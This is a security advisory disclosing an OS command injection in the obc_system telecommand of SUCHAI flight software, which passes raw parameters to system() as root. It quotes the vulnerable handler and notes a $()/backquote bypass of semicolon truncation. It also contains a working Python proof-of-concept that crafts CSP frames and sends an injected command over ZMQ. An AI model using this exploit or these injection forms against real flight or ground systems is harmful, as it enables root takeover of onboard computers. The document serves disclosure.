### Overview

- Vendor: Universidad de Chile, SPEL lab
- Product: SUCHAI Flight Software (suchai-flight-software)
- Version: 3.0.0.rc-2-25-g1c59222, commit 1c59222, branch feature/framework
- Vulnerability Class: OS Command Injection (CWE-78)
- Impact: Remote code execution as root

### Description

A vulnerability was identified in SUCHAI Flight Software v3.0.0.rc-2-25-g1c59222. The affected command is `obc_system`, registered in `src/system/cmdOBC.c` for the Linux build: its handler passes the raw parameter string received from a telecommand packet directly to the C library function `system()` without any filtering, allow-listing or authentication. The command is reachable from the remote command interface (CSP/ZMQ command port in the default deployment topology), so any party that can send text commands to the spacecraft command port can supply a string containing arbitrary shell metacharacters, and the handler runs it as a shell command with the privileges of the flight software process. In the reference Linux deployment this process runs as root, so a single injected command yields remote code execution (RCE) with root privileges: a full root shell on the onboard computer. The affected handler does not crash and returns success, so the activity leaves no crash signature; the shell side effects (files created by the injected command) are the only observable trace.

### Vulnerability details

`src/system/cmdOBC.c:42` — the command is registered with one free-form string parameter for the `LINUX` build:

```c
    cmd_add("obc_system", obc_system, "%s", 1);
```

`src/system/cmdOBC.c:156-170` — the handler passes the parameter string to `system()` unchanged; there is no validation of any kind between the telecommand interface and the shell:

```c
int obc_system(char* fmt, char* params, int nparams)
{
    if(params != NULL)
    {
        int rc = system(params);
        if(rc < 0)
        {
            LOGR(tag, "Call to system failed! (%d)", rc)
            return CMD_ERROR;
        }
        else
        {
            LOGR(tag, "Call to system returned (%d)", rc);
            return CMD_OK;
        }
    }
    ...
```

The parameter travels from the ground text command straight into the shell: the command dispatcher extracts the string argument from the received telecommand packet and calls the handler with it as `params`. Nothing constrains the content, so `id`, `id > /tmp/pwned`, or any other shell text is accepted. Related commands in the same file share the pattern of building shell operations from unvalidated parameters (obc_rm removes files by an attacker-supplied name, obc_mkdir creates attacker-named directories).

Semicolon-separated payloads are truncated by the communication layer (the telecommand text stops at `;`), but `$()` command-substitution and backquote forms bypass that truncation because they are contained within the single string parameter.

### PoC

Prerequisites: the reference deployment is running (suchai-app with the zmqhub topology; the command PUB socket connects to `tcp://127.0.0.1:8002`).

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""obc_system_rce_poc.py -- minimal PoC: one injection frame for obc_system.

The script does not start/stop the target and does not read the result.

Prerequisites (performed separately):
  1. zmqhub.py is running and listening on 8001/8002;
  2. suchai-app is running as root.

Usage:
  python3 obc_system_rce_poc.py

Payload:
  obc_system id > /tmp/pwned_ab
"""
import re
import time

import zmq

SRC_NODE = 9     # ground station node
DST_NODE = 1     # SUCHAI-FS
DST_PORT = 10    # SUCHAI command port
SRC_PORT = 53


def csp_header_bytes(prio, src_node, dst_node, dst_port, src_port):
    """32-bit CSP header: pri(2) src(5) dst(5) dport(6) sport(6) 0000 h x r c, reversed to LE."""
    fmt = "{:02b}{:05b}{:05b}{:06b}{:06b}0000{:01b}{:01b}{:01b}{:01b}"
    bits = fmt.format(prio, src_node, dst_node, dst_port, src_port, 0, 0, 0, 0)
    octets = re.findall("........", bits)[::-1]
    return bytes(int(o, 2) for o in octets)


def frame(text):
    """Wire frame: [mac_node 1B][CSP header 4B][payload text]."""
    return bytes([1]) + csp_header_bytes(2, SRC_NODE, DST_NODE, DST_PORT, SRC_PORT) + text.encode("ascii")


def main():
    ctx = zmq.Context()
    pub = ctx.socket(zmq.PUB)
    pub.connect("tcp://127.0.0.1:8002")
    print("[*] connected to 8002, waiting 5s for ZMQ handshake...")
    time.sleep(5)

    payload = "obc_system id > /tmp/pwned_ab"
    pub.send(frame(payload))
    print("[SENT] " + payload)

    pub.close(linger=0)
    ctx.term()


if __name__ == "__main__":
    main()
```

Verdict: the injected command runs with the privileges of the flight-software process (root); the screenshot below shows the result.

### Observation

![1796471584751](image/obc_system/1796471584751.png)

The screenshot shows the injected command executed by the target and the resulting `uid=0(root)` output: the injection is remote code execution (RCE) as root.

### References

- https://gitlab.com/spel-uchile/suchai-flight-software
